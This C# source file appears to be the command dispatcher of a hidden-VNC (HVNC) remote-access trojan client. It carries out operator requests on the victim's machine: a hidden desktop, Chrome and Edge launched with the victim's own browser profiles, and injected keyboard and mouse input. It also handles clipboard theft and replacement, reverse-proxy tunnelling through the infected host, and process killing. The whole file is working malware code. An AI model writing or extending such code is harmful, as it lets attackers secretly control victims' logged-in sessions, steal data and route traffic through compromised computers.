using System.Diagnostics;
using Vnc.Client.Helper;
using Vnc.Client.ReverseProxy;
using Vnc.Common.Connection.Messages;
using Vnc.Common.Connection.Messages.Requests;
using Vnc.Common.Connection.Messages.Responses;
using Vnc.Common.Helpers;

namespace Vnc.Client.Connection;

public sealed class MessageReader
{
    private readonly ClientApplication _application;

    public MessageReader(ClientApplication application)
    {
        _application = application;
    }

    public async Task ExecuteAsync(IMessage message)
    {
        switch (message)
        {
            case StartHvncRequest:
                _ = _application.HiddenDesktop.Start();
                break;
            case StopHvncRequest:
                _application.HiddenDesktop.Stop();
                break;
            case StartFirefoxRequest:
                _application.HiddenDesktop.StartProgram("firefox.exe");
                break;
            case StartExplorerRequest:
                _application.HiddenDesktop.StartProgram("explorer.exe");
                break;
            case GetMonitorsRequest:
                await _application.Client.SendMessageAsync(new GetMonitorsResponse(ScreenHelper.GetMonitors()));
                break;
            case DoKeyboardInputRequest request:
                _application.HiddenDesktop.DoKeyboardInput(request.Msg, request.Key);
                break;
            case DoMouseInputRequest request:
                _ = _application.HiddenDesktop.DoMouseEvent(request.Msg, request.WParam, request.X, request.Y);
                break;
            case ReverseProxyConnectRequest request:
                var proxyClient = new ReverseProxyClient(request, _application.Client);
                _application.Client.AddReverseProxyClient(proxyClient);
                _ = proxyClient.StartAsync();
                break;
            case ReverseProxyData response:
                if (_application.Client.GetReverseProxyClient(response.ConnectionId) is { } client)
                {
                    await client.SendAsync(response.Data);
                }
                break;
            case ReverseProxyDisconnect response:
                _application.Client.GetReverseProxyClient(response.ConnectionId)?.Disconnect();
                _application.Client.RemoveReverseProxyClient(response.ConnectionId);
                break;
            case DoUpdateFramesModeRequest request:
                _application.HiddenDesktop.UpdateMode(request.Mode);
                break;
            case KillProcessRequest request:
                KillProcess(request.Name);
                break;
            case DoStartProgram request:
                _application.HiddenDesktop.StartProgram(request.Name);
                break;
            case DoUpdateInputMode request:
                _application.HiddenDesktop.UpdateInputMode(request.IsLegacy);
                break;
            case DoStartRun:
                _application.HiddenDesktop.StartRun();
                break;
            case DoStartChromiumRequest request:
                StartChromium(request);
                break;
            case DoInstallChromeRequest:
                _ = ChromeHelper.InstallAsync(_application.ReportStatusAsync);
                break;
            case GetClipboardRequest:
                await _application.Client.SendMessageAsync(new GetClipboardResponse
                {
                    Text = WindowsClipboard.GetText()
                });
                break;
            case DoSetClipboardRequest request:
                WindowsClipboard.SetText(request.Text);
                break;
            case SendExitRequest:
                _application.Exit();
                break;
        }
    }

    private void StartChromium(DoStartChromiumRequest request)
    {
        if (request.IsChrome && !request.WithProfile && !request.WithEdgeProfile)
        {
            _application.HiddenDesktop.StartChromium("chrome");
        }
        else if (request.IsChrome && request.WithProfile && !request.WithEdgeProfile)
        {
            _application.HiddenDesktop.StartChromeWithProfile();
        }
        else if (request.IsChrome && !request.WithProfile && request.WithEdgeProfile)
        {
            _application.HiddenDesktop.StartEdgeWithProfile("chrome");
        }
        else if (request.IsEdge && !request.WithProfile)
        {
            _application.HiddenDesktop.StartChromium("msedge");
        }
        else if (request.IsEdge && request.WithProfile)
        {
            _application.HiddenDesktop.StartEdgeWithProfile("msedge");
        }
        else
        {
            _application.HiddenDesktop.StartChromium(request.Name);
        }
    }

    private static void KillProcess(string name)
    {
        try
        {
            foreach (Process process in Process.GetProcessesByName(name))
            {
                process.Kill();
            }
        }
        catch (Exception exception)
        {
            Console.WriteLine($"Unable to stop process '{name}': {exception.Message}");
        }
    }
}
